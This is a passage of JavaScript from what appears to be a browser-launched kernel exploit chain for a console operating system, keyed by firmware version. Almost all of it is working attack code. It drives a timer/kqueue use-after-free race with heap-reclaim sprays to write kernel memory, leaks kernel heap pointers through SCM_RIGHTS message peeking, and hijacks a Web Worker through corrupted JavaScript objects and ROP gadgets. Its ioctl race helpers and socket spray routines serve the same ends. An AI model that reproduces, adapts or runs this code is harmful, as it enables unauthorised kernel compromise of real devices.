&& (p.read4(workerDoneWord.addr) >>> 0) === 1;
}
if (workerTaskDispatched)
workerSchedulingRestored = workerComplete
&& (p.read4(workerRestoreDone.addr) >>> 0) === 1
&& readI32(workerRestoreRc) === 0
&& readI32(workerRestorePrioRc) === 0
&& readI32(workerRestoreCheckRc) === 0
&& readI32(workerRestorePrioCheckRc) === 0
&& bytesEqual(workerRestoredMask,
workerSavedMask, 16)
&& bytesEqual(workerRestoredPrio,
workerSavedPrio, 4);
else
workerSchedulingRestored = true;
if (installed && workerTaskDispatched && workerComplete
&& !drainResult)
drainResult = invoke(function () {
drainRem.u8.fill(0);
return sc(SYS.nanosleep, drainReq.addr,
drainRem.addr).i32;
});
const drainOk = !!drainResult
&& (drainResult.rc === 0
|| (drainResult.rc === -1
&& drainResult.errno === EINTR));
taskKnownDone = winner >= 0 && workerComplete
&& workerSchedulingRestored
&& nativeHrtAdded && nativeDeleteSelected
&& nativeDeleteReturned
&& readI32(evfWaitRc) === 0
&& evfOutPattern.dv.getUint32(0, true) === 1
&& readI32(evfSetRc) === 0
&& drainOk && taskBarrierPassed
&& readI32(addRc) === 0
&& readI32(deleteRc) === 0;
if (!riskFired || preHrtAbort) {
if (kq >= 0) kqCleanup = invoke(function () {
return sc(SYS.close, kq).i32;
});
socketCleanup = closeSockets();
if (!workerTaskDispatched || workerComplete) {
if (evf >= 0) evfCleanup = invoke(function () {
return sc(SYS.evf_delete, evf).i32;
});
if (installed && (!workerTaskDispatched || drainOk))
handlerCleanup = invoke(function () {
return sc(SYS.sigaction, SIGWINCH,
oldSa.addr, 0).i32;
});
if (workerTaskDispatched
&& !workerSchedulingRestored) {
pageReloadRequired = true;
hrtPinnedPhaseUnknown = true;
}
} else {
pageReloadRequired = true;
hrtPinnedPhaseUnknown = true;
}
const preFireCleanupVerified =
(kq < 0 || (!!kqCleanup && kqCleanup.rc === 0))
&& !!socketCleanup
&& socketCleanup.cleared === socketCleanup.total
&& socketCleanup.closed === socketCleanup.total
&& (evf < 0
|| (!!evfCleanup && evfCleanup.rc === 0))
&& (!installed
|| (!!handlerCleanup
&& handlerCleanup.rc === 0));
if (!preFireCleanupVerified) {
pageReloadRequired = true;
hrtPinnedPhaseUnknown = true;
}
} else if (postHrtAbort) {
cleanupDeferred = true;
hrtDeferredState = true;
if (kq >= 0) hrtDeferredKqs.push(kq);
socketCleanup = closeSockets();
if (!workerTaskDispatched || workerComplete) {
if (evf >= 0) evfCleanup = invoke(function () {
return sc(SYS.evf_delete, evf).i32;
});
if (installed && (!workerTaskDispatched || drainOk))
handlerCleanup = invoke(function () {
return sc(SYS.sigaction, SIGWINCH,
oldSa.addr, 0).i32;
});
} else {
pageReloadRequired = true;
hrtPinnedPhaseUnknown = true;
}
} else if (taskKnownDone) {
if (kq >= 0) kqCleanup = invoke(function () {
return sc(SYS.close, kq).i32;
});
if (kqCleanup && kqCleanup.rc === 0) {
socketCleanup = closeSockets();
if (evf >= 0) evfCleanup = invoke(function () {
return sc(SYS.evf_delete, evf).i32;
});
if (evf < 0 || (evfCleanup
&& evfCleanup.rc === 0)) {
if (installed) handlerCleanup = invoke(function () {
return sc(SYS.sigaction, SIGWINCH,
oldSa.addr, 0).i32;
});
}
if (evf >= 0 && (!evfCleanup
|| evfCleanup.rc !== 0)) {
cleanupDeferred = true;
hrtDeferredState = true;
}
} else {
cleanupDeferred = true;
hrtDeferredState = true;
if (kq >= 0) hrtDeferredKqs.push(kq);
for (let i = 0; i < sockets.length; i++)
hrtDeferredFds.push(sockets[i]);
}
} else {
cleanupDeferred = true;
hrtDeferredState = true;
if (kq >= 0) hrtDeferredKqs.push(kq);
for (let i = 0; i < sockets.length; i++)
hrtDeferredFds.push(sockets[i]);
}
const mainSchedulingUnsafe = savedAffValid
&& savedPrioValid && (!restoredReadback
|| !restoredReadback.affinityMatches
|| !restoredReadback.priorityMatches);
const nativeMainRestoreUnsafe = riskFired
&& (readI32(nativeAffRc) !== 0
|| readI32(nativePrioRc) !== 0
|| readI32(nativeAffCheckRc) !== 0
|| readI32(nativePrioCheckRc) !== 0
|| !bytesEqual(mainNativeRestoredMask,
savedMask, 16)
|| !bytesEqual(mainNativeRestoredPrio,
savedPrio, 4));
if (mainSchedulingUnsafe) {
pageReloadRequired = true;
hrtPinnedPhaseUnknown = true;
}
if ((riskFired && (mainSchedulingUnsafe
|| nativeMainRestoreUnsafe))
|| (riskFired && workerTaskDispatched
&& !workerSchedulingRestored))
hrtDeferredState = true;
hrtA4TransactionActive = false;
}
if (mainPreflightAffinityResult
&& mainPreflightPriorityResult)
requestedReadback = {
affinity: mainPreflightAffinityResult,
priority: mainPreflightPriorityResult,
affinityMatches: mainPreflightAffinityMatches,
priorityMatches: mainPreflightPriorityMatches,
mask: bytesHex(mainNativeWorkMask, 16),
rtprio: bytesHex(mainNativeWorkPrio, 4)
};
const clockVals = clockRc.map(readI32), times = ts.map(readNs);
const clocksOk = chainReturned && clockVals.every(function (v) {
return v === 0;
}) && times.every(function (v) { return Number.isFinite(v); });
const clockPacingReleaseToFirstRendezvousNs = clocksOk
? times[2] - times[1] : null;
const clockFirstRendezvousToPostDeleteNs = clocksOk
? times[3] - times[2] : null;
const clockPreAddToPostBoundsNs = clocksOk
? times[1] - times[0] : null;
const clockPreAddToFirstRendezvousNs = clocksOk
? times[2] - times[0] : null;
const tscPreAdd = qwordAt(tscRecord, 0x00);
const tscPostAdd = qwordAt(tscRecord, 0x08);
const tscAddBracketCycles = chainReturned
? qwordDelta(tscPostAdd, tscPreAdd) : null;
const tscAddBracketNs = tscAddBracketCycles !== null
? tscAddBracketCycles * 1000000000 / tscFrequency : null;
const tscAddBracketPassed = Number.isFinite(tscAddBracketNs)
&& tscAddBracketNs >= 0
&& tscAddBracketNs < HRT_A4_MAX_ADD_BRACKET_NS;
const tscGuardedWindowPassed = tscAddBracketCycles !== null
&& tscAddBracketCycles
< tscUpperCycles - tscLowerCycles;
const workerKillReturnNs = readI32(workerClockRc[0]) === 0
? readNs(workerSignalTs[0]) : null;
const killReturnFromFirstRendezvousClockNs = clocksOk
&& Number.isFinite(workerKillReturnNs)
? workerKillReturnNs - times[2] : null;
let sprayOk = 0;
for (let i = 0; i < sprayRc.length; i++)
if (readI32(sprayRc[i]) === 0) sprayOk++;
const kills = workerKillRc.map(readI32);
const mainPreflightEntered = mainSchedulingVerified
&& !!requestedReadback
&& requestedReadback.affinityMatches
&& requestedReadback.priorityMatches;
const nativeMainRestored = chainReturned
&& readI32(nativeAffRc) === 0
&& readI32(nativePrioRc) === 0
&& readI32(nativeAffCheckRc) === 0
&& readI32(nativePrioCheckRc) === 0
&& bytesEqual(mainNativeRestoredMask, savedMask, 16)
&& bytesEqual(mainNativeRestoredPrio, savedPrio, 4);
const schedulingRestored = nativeMainRestored
&& !!restoredReadback
&& restoredReadback.affinityMatches
&& restoredReadback.priorityMatches;
const eventRendezvousPassed = chainReturned
&& readI32(evfSetRc) === 0
&& readI32(evfWaitRc) === 0
&& evfOutPattern.dv.getUint32(0, true) === 1;
const postGoOrderingPassed = chainReturned
&& readI32(mainPostGoCmp) === 0
&& readI32(finalPostGoCmp) === 0
&& (p.read4(workerPostGo.addr) >>> 0) === 1;
const readbackPassed = winner >= 0;
const cleanupVerified = !cleanupDeferred
&& (kq < 0 || (!!kqCleanup && kqCleanup.rc === 0))
&& !!socketCleanup
&& socketCleanup.cleared === socketCleanup.total
&& socketCleanup.closed === socketCleanup.total
&& (evf < 0
|| (!!evfCleanup && evfCleanup.rc === 0))
&& (!installed
|| (!!handlerCleanup && handlerCleanup.rc === 0));
if ((!riskFired || preHrtAbort) && !cleanupVerified) {
pageReloadRequired = true;
hrtPinnedPhaseUnknown = true;
}
if (riskFired && !cleanupVerified) {
cleanupDeferred = true;
hrtDeferredState = true;
}
const passed = riskFired && chainReturned
&& !!a4PlanAudit && a4PlanAudit.passed
&& nativeHrtAdded && nativeDeleteSelected
&& nativeDeleteReturned
&& nativeAbortCode === HRT_A4_ABORT.NONE
&& tscAddBracketPassed && tscGuardedWindowPassed
&& readI32(addRc) === 0
&& readI32(deleteRc) === 0 && sprayOk > 0
&& kills.length === 1 && kills[0] === 0
&& (p.read4(workerKillAttempted.addr) >>> 0) === 1
&& (p.read4(workerKillReturned.addr) >>> 0) === 1
&& (p.read4(workerSignalSuppressed.addr) >>> 0) === 0
&& workerComplete && taskKnownDone
&& workerPinned && workerSchedulingRestored
&& eventRendezvousPassed && postGoOrderingPassed
&& mainPreflightEntered
&& readbackPassed && schedulingRestored
&& cleanupVerified;
return {
proof: "HRT-UAF-WRITE-A4", firmware: key,
risk: "one-shot potentially blocking signal-aborted detach and malloc-128 reclaim",
passed: passed,
claim: passed
? "fixed-offset bit-clear into an attacker-reclaimed malloc-128 object, independently read back"
: "no kernel-write claim",
stage: stage, baseCount: baseCount,
operationError: operationError,
fireCount: fireCount,
windowProbeCount: windowGate.count,
phaseReleaseCount: phaseGate.count,
targetReleaseNs: TARGET_RELEASE_NS,
goLeadCalls: goLeadCalls,
schedulePlanVersion: HRT_SCHEDULE_PLAN_VERSION,
windowPlanVersion: HRT_WINDOW_PLAN_VERSION,
workerDelayCalls: HRT_WORKER_DELAY_CALLS,
workerEventWaitTimeoutUs: null,
workerReadyTimeoutMs: HRT_WORKER_READY_TIMEOUT_MS,
forcedFireCount: forcedFireCount,
core: core,
calibration: calibration,
structuralGate: a4StructuralGate,
dispatchGuardGate: dispatchGuardGate,
planAudit: a4PlanAudit,
nativeControl: {
hrtAdded: nativeHrtAdded,
deleteSelected: nativeDeleteSelected,
deleteReturned: nativeDeleteReturned,
abortCode: "0x" + (nativeAbortCode >>> 0)
.toString(16).padStart(8, "0"),
preHrtAbort: preHrtAbort,
postHrtAbort: postHrtAbort,
branchPolicy:
"ADD==0 && evf_set==0 && memcmp#1==0 && memcmp#2==0 && guarded-window",
workerSignalPolicy:
"evf_wait==0 && deleteSelected==1 && deleteReturned==0 -> thr_kill-first; otherwise no-signal restore",
tsc: { serialized: true, method: "CPUID-RDTSC",
frequency: tscFrequency,
processCounterFrequency: processFrequency,
frequencyCrossChecked:
processFrequency === tscFrequency,
processCounterMonotonic: !!processCounterBefore
&& !!processCounterAfter
&& qwordGreater(processCounterAfter,
processCounterBefore),
lowerNsFromPostAdd: HRT_A4_DELETE_MIN_NS,
nominalUpperNsFromPreAdd:
HRT_A4_DELETE_MAX_NS,
dispatchGuardNs: dispatchGuardGate.guardNs,
dispatchGuardCycles:
dispatchGuardGate.guardCycles,
dispatchGuardAgeAtEntryMs:
dispatchGuardAgeMs,
attestedArmBracketNs:
attestedArmBracketNs,
attestedResidualUseNs:
attestedResidualUseNs,
lowerCycles: tscLowerCycles,
nominalUpperCycles: tscNominalUpperCycles,
guardedUpperCycles: tscUpperCycles,
liveAddBracketCycles: tscAddBracketCycles,
liveAddBracketNs: tscAddBracketNs,
liveAddBracketWithinConfiguredWindow:
tscAddBracketPassed,
guardedWindowViable:
tscGuardedWindowPassed,
samples: {
preAdd: tscPreAdd,
postAdd: tscPostAdd,
firstUpper: qwordAt(tscRecord, 0x28),
finalUpper: qwordAt(tscRecord, 0x30)
},
hardCap: HRT_A4_TSC_HARD_CAP }
},
mainTid: tid.dv.getUint32(0, true) >>> 0,
riskFired: riskFired, chainReturned: chainReturned,
syscallRc: { add: readI32(addRc),
atomicDisabledOnAdd: true,
delete: readI32(deleteRc),
eventSet: readI32(evfSetRc),
eventWait: readI32(evfWaitRc),
preflightSetAffinity: readI32(mainSetAffRc),
preflightSetPriority: readI32(mainSetPrioRc),
nativeRestoreAffinity: readI32(nativeAffRc),
nativeRestorePriority: readI32(nativePrioRc) },
timingNs: {
clockPreAddToPostBounds:
clockPreAddToPostBoundsNs,
clockPacingReleaseToFirstRendezvous:
clockPacingReleaseToFirstRendezvousNs,
clockFirstRendezvousToPostDelete:
clockFirstRendezvousToPostDeleteNs,
clockPreAddToFirstRendezvous:
clockPreAddToFirstRendezvousNs,
clockPositions: [
"before pre-add serialized TSC sample",
"after EV_ADD return and post-add bound construction; before pacing",
"after evf_set return; immediately before first memcmp",
"after EV_DELETE return; before reclaim spray"
],
workerPostKillClockRc: readI32(workerClockRc[0]),
killReturnFromFirstRendezvousClock:
killReturnFromFirstRendezvousClockNs,
killReturnAfterDeleteEnd: clocksOk
&& Number.isFinite(workerKillReturnNs)
? workerKillReturnNs > times[3] : null,
requestTimestampPolicy:
"no pre-kill clock; native delete-state gates precede thr_kill" },
worker: { result: workerResult,
complete: workerComplete, drain: drainResult,
nativeReady: p.read4(nativeReady.addr) >>> 0,
eventWaitRc: readI32(evfWaitRc),
eventPattern:
evfOutPattern.dv.getUint32(0, true),
gateStage: p.read4(workerGateStage.addr) >>> 0,
deleteSelectedObserved:
(p.read4(workerGateStage.addr) >>> 0) >= 3,
deleteNotReturnedObserved:
(p.read4(workerKillAttempted.addr) >>> 0) === 1,
killAttempted:
p.read4(workerKillAttempted.addr) >>> 0,
killReturned:
p.read4(workerKillReturned.addr) >>> 0,
signalSuppressed:
p.read4(workerSignalSuppressed.addr) >>> 0,
doneWord: p.read4(workerDoneWord.addr) >>> 0,
thrKillRc: kills },
workerAffinity: {
savedValid: workerSavedValid,
savedMask: bytesHex(workerSavedMask, 16),
core: workerCore,
targetMask: bytesHex(workerOneMask, 16),
savedRtprio: bytesHex(workerSavedPrio, 4),
targetRtprio: bytesHex(workerWorkPrio, 4),
read: workerReadResult,
readRc: readI32(workerReadRc),
nativeTaskDispatched: workerTaskDispatched,
pinRc: readI32(workerPinRc),
pinPrioRc: readI32(workerPinPrioRc),
pinCheckRc: readI32(workerPinCheckRc),
pinPrioCheckRc: readI32(workerPinPrioCheckRc),
pinnedMask: workerPinnedMask,
pinned: workerPinned,
restoreRc: readI32(workerRestoreRc),
restorePrioRc: readI32(workerRestorePrioRc),
restoreCheckRc: readI32(workerRestoreCheckRc),
restorePrioCheckRc:
readI32(workerRestorePrioCheckRc),
restoredMask: bytesHex(workerRestoredMask, 16),
restoredRtprio: bytesHex(workerRestoredPrio, 4),
restored: workerSchedulingRestored
},
rendezvous: {
type: "same-core-fifo-block-handoff",
passed: eventRendezvousPassed,
postGoOrderingPassed: postGoOrderingPassed,
firstPostGoCompareRc: readI32(mainPostGoCmp),
finalPostGoCompareRc: readI32(finalPostGoCmp),
workerPostGoMarker:
p.read4(workerPostGo.addr) >>> 0,
sameCore: workerCore === core,
mainRtp: RTP,
workerRtp: HRT_WORKER_RTP,
waitFlags: HRT_EVF_WAIT_FLAGS,
timeoutUsec: null,
cleanup: evfCleanup,
heldEvf: evf >= 0 && (!evfCleanup
|| evfCleanup.rc !== 0) ? evf : null },
reclaim: { requested: sprayCount, successful: sprayOk,
optionLength: RTHDR_LEN, flagsOffset: FLAGS_OFF,
before: "0x" + FLAGS_BEFORE.toString(16),
after: "0x" + FLAGS_AFTER.toString(16),
winner: winner, readbackRounds: readbackRounds,
winnerIndices: winnerIndices,
exactTemplateExceptFlags: readbackPassed,
independentlyReadBack: readbackPassed },
taskBarrier: taskBarrier,
taskBarrierPassed: taskBarrierPassed,
taskKnownDone: taskKnownDone,
mainEntryMode: "js-preflight-readback",
mainSchedulingTouched: mainSchedulingTouched,
mainPreflightEntered: mainPreflightEntered,
mainSetAffinityResult: mainSetAffinityResult,
mainSetPriorityResult: mainSetPriorityResult,
nativeMainRestored: nativeMainRestored,
requestedReadback: requestedReadback,
schedulingRestored: schedulingRestored,
restoredReadback: restoredReadback,
socketCleanup: socketCleanup, kqCleanup: kqCleanup,
handlerCleanup: handlerCleanup,
cleanupVerified: cleanupVerified,
cleanupDeferred: cleanupDeferred,
heldKqs: cleanupDeferred ? hrtDeferredKqs.slice(0) : [],
heldFds: cleanupDeferred ? hrtDeferredFds.slice(0) : [],
pageReloadRequired: pageReloadRequired,
powerCycleRequired: riskFired && (cleanupDeferred
|| !cleanupVerified || !schedulingRestored
|| (workerTaskDispatched
&& !workerSchedulingRestored))
};
};
const hrtSignalProof = function () {
const SIGALRM = 14, ITIMER_REAL = 0, EINTR = 4;
const sa = alloc(0x20), oldSa = alloc(0x20);
const it = alloc(0x20), disarm = alloc(0x20);
const req = alloc(0x10), rem = alloc(0x10);
sa.u8.fill(0); oldSa.u8.fill(0);
it.u8.fill(0); disarm.u8.fill(0);
req.u8.fill(0); rem.u8.fill(0);
put(sa.dv, 0, G.POP_RAX_RET.add32(1));
sa.dv.setUint32(8, 0, true);
it.dv.setUint32(8, 30000, true);
it.dv.setUint32(24, 30000, true);
req.dv.setUint32(8, 200000000, true);
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
let installed = false;
try {
const sr = sc(SYS.sigaction, SIGALRM, sa.addr, oldSa.addr).i32;
if (sr !== 0) return { passed: false, stage: "sigaction", rc: sr, errno: getErrno() };
installed = true;
const tr = sc(SYS.setitimer, ITIMER_REAL, it.addr, 0).i32;
if (tr !== 0) return { passed: false, stage: "setitimer", rc: tr, errno: getErrno() };
const t0 = Date.now();
const nr = sc(SYS.nanosleep, req.addr, rem.addr).i32;
const elapsedMs = Date.now() - t0;
const en = nr === -1 ? getErrno() : 0;
return {
passed: nr === -1 && en === EINTR && elapsedMs < 150,
nanosleep: nr,
errno: en,
elapsedMs: elapsedMs,
expected: "rc=-1 errno=4 elapsed about 30ms"
};
} finally {
try { sc(SYS.setitimer, ITIMER_REAL, disarm.addr, 0); } catch (_) {}
if (installed) {
try { sc(SYS.sigaction, SIGALRM, oldSa.addr, 0); } catch (_) {}
}
}
};
const scmPeekProof = function () {
const AF_UNIX = 1, MSG_PEEK = 2;
const SCM_RIGHTS = 1, PASSED = 4;
const missing = [];
[SYS.socketpair, SYS.sendmsg, SYS.recvmsg, SYS.socket,
SYS.close].forEach(function (nr) {
if (!stubAddr.has(nr)) missing.push(nr);
});
if (missing.length) {
return { proof: "SCM-RIGHTS-PEEK-HEAP-LEAK",
passed: false, stage: "missing-genuine-stub",
missing: missing, destructiveWorkAttempted: false };
}
const errorFn = libkernelBase.add32(off.k__error);
const getErrno = function () {
const ep = callAddr(errorFn);
return p.read4(new int64(ep.lo, ep.hi)) | 0;
};
const qhex = function (dv, at) {
const lo = (dv.getUint32(at, true) >>> 0)
.toString(16).padStart(8, "0");
const hi = (dv.getUint32(at + 4, true) >>> 0)
.toString(16).padStart(8, "0");
return "0x" + hi + lo;
};
const makeMsg = function (ctrl, ctrlLen) {
const byte = alloc(0x10), iov = alloc(0x10);
const msg = alloc(0x38);
byte.u8.fill(0); iov.u8.fill(0); msg.u8.fill(0);
byte.u8[0] = 0x41;
put(iov.dv, 0, byte.addr);
put(iov.dv, 8, 1);
put(msg.dv, 0x10, iov.addr);
put(msg.dv, 0x18, 1);
put(msg.dv, 0x20, ctrl.addr);
msg.dv.setUint32(0x28, ctrlLen >>> 0, true);
return msg;
};
const sv = alloc(8), sendCtrl = alloc(0x40);
const recvCtrl = alloc(0x80);
sv.u8.fill(0xff); sendCtrl.u8.fill(0);
recvCtrl.u8.fill(0);
let left = -1, right = -1;
const passedFds = [];
let sendRc = -1, sendErrno = 0, peekRc = -1, peekErrno = 0;
let msgControlLen = 0, cmsgLen = 0, cmsgLevel = 0;
let cmsgType = 0, msgFlags = 0;
const pointers = [], deltas = [];
let drainRc = -1, drainErrno = 0, drainCmsgLen = 0;
const receivedFds = [];
try {
const pairRc = sc(SYS.socketpair, AF_UNIX, SOCK_STREAM,
0, sv.addr).i32;
if (pairRc !== 0) {
return { proof: "SCM-RIGHTS-PEEK-HEAP-LEAK",
passed: false, stage: "socketpair",
rc: pairRc, errno: getErrno(),
destructiveWorkAttempted: false };
}
left = sv.dv.getInt32(0, true);
right = sv.dv.getInt32(4, true);
for (let i = 0; i < PASSED; ++i) {
const fd = sc(SYS.socket, AF_INET6, SOCK_DGRAM, 0).i32;
if (fd < 0) {
return { proof: "SCM-RIGHTS-PEEK-HEAP-LEAK",
passed: false, stage: "passed-fd-" + i,
errno: getErrno(), opened: passedFds.length,
destructiveWorkAttempted: false };
}
passedFds.push(fd);
}
sendCtrl.dv.setUint32(0, 0x20, true);
sendCtrl.dv.setUint32(4, SOL_SOCKET, true);
sendCtrl.dv.setUint32(8, SCM_RIGHTS, true);
for (let i = 0; i < PASSED; ++i)
sendCtrl.dv.setInt32(0x10 + i * 4, passedFds[i], true);
const sendMsg = makeMsg(sendCtrl, 0x20);
sendRc = sc(SYS.sendmsg, left, sendMsg.addr, 0).i32;
if (sendRc < 0) sendErrno = getErrno();
if (sendRc !== 1) {
return { proof: "SCM-RIGHTS-PEEK-HEAP-LEAK",
passed: false, stage: "sendmsg", rc: sendRc,
errno: sendErrno,
destructiveWorkAttempted: false };
}
const recvMsg = makeMsg(recvCtrl, recvCtrl.len);
peekRc = sc(SYS.recvmsg, right, recvMsg.addr, MSG_PEEK).i32;
if (peekRc < 0) peekErrno = getErrno();
msgControlLen = recvMsg.dv.getUint32(0x28, true) >>> 0;
msgFlags = recvMsg.dv.getUint32(0x2c, true) >>> 0;
cmsgLen = recvCtrl.dv.getUint32(0, true) >>> 0;
cmsgLevel = recvCtrl.dv.getUint32(4, true) >>> 0;
cmsgType = recvCtrl.dv.getUint32(8, true) >>> 0;
for (let i = 0; i < PASSED; ++i) {
const at = 0x10 + i * 8;
const lo = recvCtrl.dv.getUint32(at, true) >>> 0;
const hi = recvCtrl.dv.getUint32(at + 4, true) >>> 0;
pointers.push({ value: qhex(recvCtrl.dv, at),
canonicalKernel: hi >= 0xffff8000
&& !(hi === 0xffffffff
&& lo === 0xffffffff) });
if (i) {
const prevLo = recvCtrl.dv.getUint32(at - 8, true) >>> 0;
const prevHi = recvCtrl.dv.getUint32(at - 4, true) >>> 0;
deltas.push(hi === prevHi ? ((lo - prevLo) | 0) : null);
}
}
const drainCtrl = alloc(0x80);
drainCtrl.u8.fill(0);
const drainMsg = makeMsg(drainCtrl, drainCtrl.len);
drainRc = sc(SYS.recvmsg, right, drainMsg.addr, 0).i32;
if (drainRc < 0) drainErrno = getErrno();
drainCmsgLen = drainCtrl.dv.getUint32(0, true) >>> 0;
if (drainRc === 1
&& drainCtrl.dv.getUint32(4, true) === SOL_SOCKET
&& drainCtrl.dv.getUint32(8, true) === SCM_RIGHTS
&& drainCmsgLen >= 0x10) {
const count = Math.min(PASSED,
((drainCmsgLen - 0x10) / 4) | 0);
for (let i = 0; i < count; ++i) {
const fd = drainCtrl.dv.getInt32(0x10 + i * 4, true);
if (fd >= 0) receivedFds.push(fd);
}
}
const leaked = pointers.filter(function (x) {
return x.canonicalKernel;
}).length;
const shapeOk = peekRc === 1 && cmsgLevel === SOL_SOCKET
&& cmsgType === SCM_RIGHTS && cmsgLen >= 0x30
&& msgControlLen >= cmsgLen;
return {
proof: "SCM-RIGHTS-PEEK-HEAP-LEAK",
firmware: key,
destructiveWorkAttempted: false,
kernelWriteAttempted: false,
passed: shapeOk && leaked === PASSED,
send: [sendRc, sendErrno],
peek: [peekRc, peekErrno],
msgControlLen: msgControlLen,
cmsg: [cmsgLen, "0x" + cmsgLevel.toString(16), cmsgType],
msgFlags: "0x" + msgFlags.toString(16),
drain: [drainRc, drainErrno, drainCmsgLen,
receivedFds.length],
pointers: pointers,
lowDwordDeltas: deltas,
scrubExpectedOn1352: key === "13.52",
verdict: shapeOk && leaked === PASSED
? "raw struct file pointers disclosed; heap KVA only"
: "no complete raw-pointer disclosure"
};
} finally {
for (let i = 0; i < receivedFds.length; ++i) {
try { sc(SYS.close, receivedFds[i]); } catch (_) {}
}
for (let i = 0; i < passedFds.length; ++i) {
try { sc(SYS.close, passedFds[i]); } catch (_) {}
}
if (left >= 0) try { sc(SYS.close, left); } catch (_) {}
if (right >= 0) try { sc(SYS.close, right); } catch (_) {}
}
};
let fireWorkerAsync = null, workerRet = null;
try {
worker = new Worker("rpc_worker.js");
rpc = makeRpc(worker);
await rpc("ping");
const markerArr = await rpc("init", SENT_LO, SENT_HI);
keepAlive.push(markerArr);
const D = bufAddr(markerArr.buffer);
const ptrish = function (v) { return v.hi > 0 && v.hi < 0x10000 && (v.low & 7) === 0; };
if ((p.read4(D) >>> 0) === SENT_LO) {
const storage = p.read8(D.add32(0x10));
const markerCell = ptrish(storage) ? p.read8(storage.add32(8)) : null;
if (markerCell && ptrish(markerCell)) {
const butterfly = p.read8(markerCell.add32(8));
let wMaster = null, wVictim = null, wLeak = null;
for (let k = 1; k <= 8; ++k) {
const val = p.read8(butterfly.sub32(8 * k));
if (!ptrish(val)) continue;
const inl = p.read8(val.add32(0x10)); const len = p.read4(val.add32(0x18)) >>> 0;
if (inl.hi === 0 && inl.low === 2) { if (!wLeak) wLeak = val; }
else if (inl.hi > 0 && len === 6) { if (!wMaster) wMaster = val; }
else if (inl.hi > 0 && len === 0x30) { if (!wVictim) wVictim = val; }
}
if (wMaster && wVictim && wLeak) {
wMasterAddr = wMaster; origWorkerVector = p.read8(wMaster.add32(0x10));
p.write8(wMaster.add32(0x10), wVictim); workerWired = true;
await rpc("setup", wLeak.low, wLeak.hi);
await rpc("armPivot", G.G0.low, G.G0.hi); workerArmed = true;
fireWorkerAsync = function (num, args) {
const t = stubAddr.get(num); const b = callInsts(wrkCtx, t, args);
layout(wrkCtx, b.insts, b.targetIdx); return rpc("fire", wrkCtx.S.low, wrkCtx.S.hi);
};
workerRet = function () { return { lo: wrkCtx.frameDv.getUint32(0, true), hi: wrkCtx.frameDv.getUint32(4, true), i32: wrkCtx.frameDv.getUint32(0, true) | 0 }; };
await fireWorkerAsync(SYS.getpid, []);
mark("REPL-WORKER", "wired; worker pid=" + workerRet().i32);
} else mark("REPL-WORKER", "walk-no-triplet (single-thread REPL)");
} else mark("REPL-WORKER", "marker-walk-failed (single-thread REPL)");
} else mark("REPL-WORKER", "transfer-failed (single-thread REPL)");
} catch (e) { mark("REPL-WORKER", "ERR " + (e && e.message ? e.message : e)); }
const hx = function (dv, off) { return (dv.getUint32(off + 4, true) >>> 0).toString(16) + "_" + (dv.getUint32(off, true) >>> 0).toString(16); };
const raceDce = function (id, preSpin) {
if (!fireWorkerAsync) return "NO-WORKER";
const d0 = alloc(0x58); d0.dv.setUint32(0, 0, true); d0.dv.setUint32(4, id >>> 0, true);
const d1 = alloc(0x58); d1.dv.setUint32(0, 1, true); d1.dv.setUint32(4, id >>> 0, true);
const t = fireWorkerAsync(SYS.ioctl, [dfd, 0xC0588212, d1.addr]);
for (let i = 0; i < (preSpin | 0); i++) sc(SYS.getpid);
const r0 = sc(SYS.ioctl, dfd, 0xC0588212, d0.addr).i32;
return t.then(function () { return { op0: r0, op1: workerRet().i32, l10: hx(d0.dv, 8), l18: hx(d0.dv, 16) }; });
};
const timeOp0 = function (id) {
const d = alloc(0x58); d.dv.setUint32(0, 0, true); d.dv.setUint32(4, id >>> 0, true);
const t0 = Date.now();
const r = sc(SYS.ioctl, dfd, 0xC0588212, d.addr).i32;
const ms = Date.now() - t0;
return { op0: r, ms: ms, cleanup: dceop(1, id), l10: hx(d.dv, 8), l18: hx(d.dv, 16) };
};
const roleSwap = function (id, preSpin) {
if (!fireWorkerAsync) return "NO-WORKER";
const a = alloc(0x58); a.dv.setUint32(0, 0, true); a.dv.setUint32(4, id >>> 0, true);
const b = alloc(0x58); b.dv.setUint32(0, 1, true); b.dv.setUint32(4, id >>> 0, true);
const t = fireWorkerAsync(SYS.ioctl, [dfd, 0xC0588212, a.addr]);
for (let i = 0; i < (preSpin | 0); i++) sc(SYS.getpid);
const r1 = sc(SYS.ioctl, dfd, 0xC0588212, b.addr).i32;
return t.then(function () {
return { id: id, spin: preSpin | 0, op0: workerRet().i32, op1: r1,
l10: hx(a.dv, 8), l18: hx(a.dv, 16) };
});
};
const scanRace = async function (baseId, spins) {
const rows = []; let id = (baseId | 0) || 0x20;
for (let i = 0; i < spins.length && id <= 0xFF; i++, id++)
rows.push(await roleSwap(id, spins[i]));
return rows;
};
let rSocks = null;
const rOpen = function (n) { rSocks = []; for (let i = 0; i < (n | 0); i++) { const f = sc(SYS.socket, 28, 2, 0).i32; if (f >= 0) rSocks.push(f); } return rSocks.length; };
const rBuf = function (mLo, mHi) {
const b = alloc(2040); b.u8.fill(0);
b.dv.setUint8(1, 254); b.dv.setUint8(3, 127);
for (let o = 0x10; o + 8 <= 2040; o += 8) { b.dv.setUint32(o, mLo >>> 0, true); b.dv.setUint32(o + 4, mHi >>> 0, true); }
return b;
};
const rSpray = function (mLo, mHi) { let ok = 0; if (rSocks) { const b = rBuf(mLo, mHi); for (let i = 0; i < rSocks.length; i++) if (sc(SYS.setsockopt, rSocks[i], 41, 51, b.addr, 2040).i32 === 0) ok++; } return ok; };
const rFree = function () { let n = 0; if (rSocks) for (let i = 0; i < rSocks.length; i++) if (sc(SYS.setsockopt, rSocks[i], 41, 51, 0, 0).i32 === 0) n++; return n; };
let u512Socks = [], u512Live = [], u512Scratch = null;
let u512CleanupUncertain = false;
const u512Open = function (n) {
n = Math.max(0, Math.min(256, n | 0));
if (u512CleanupUncertain)
return { error: "CLEANUP-UNCERTAIN-OPEN-A-FRESH-PAGE" };
if (u512Socks.length) return { error: "CLOSE-FIRST", total: u512Socks.length };
for (let i = 0; i < n; ++i) {
const fd = sc(SYS.socket, 2, 2, 17).i32;
if (fd < 0) break;
u512Socks.push(fd); u512Live.push(false);
}
return { opened: u512Socks.length, cap: 256 };
};
const u512GetScratch = function () {
if (u512Scratch) return u512Scratch;
const opt = alloc(0x28), sa = alloc(0x10), data = alloc(0x200);
opt.u8.fill(0); sa.u8.fill(0); data.u8.fill(0);
sa.u8[0] = 0x10; sa.u8[1] = 2;
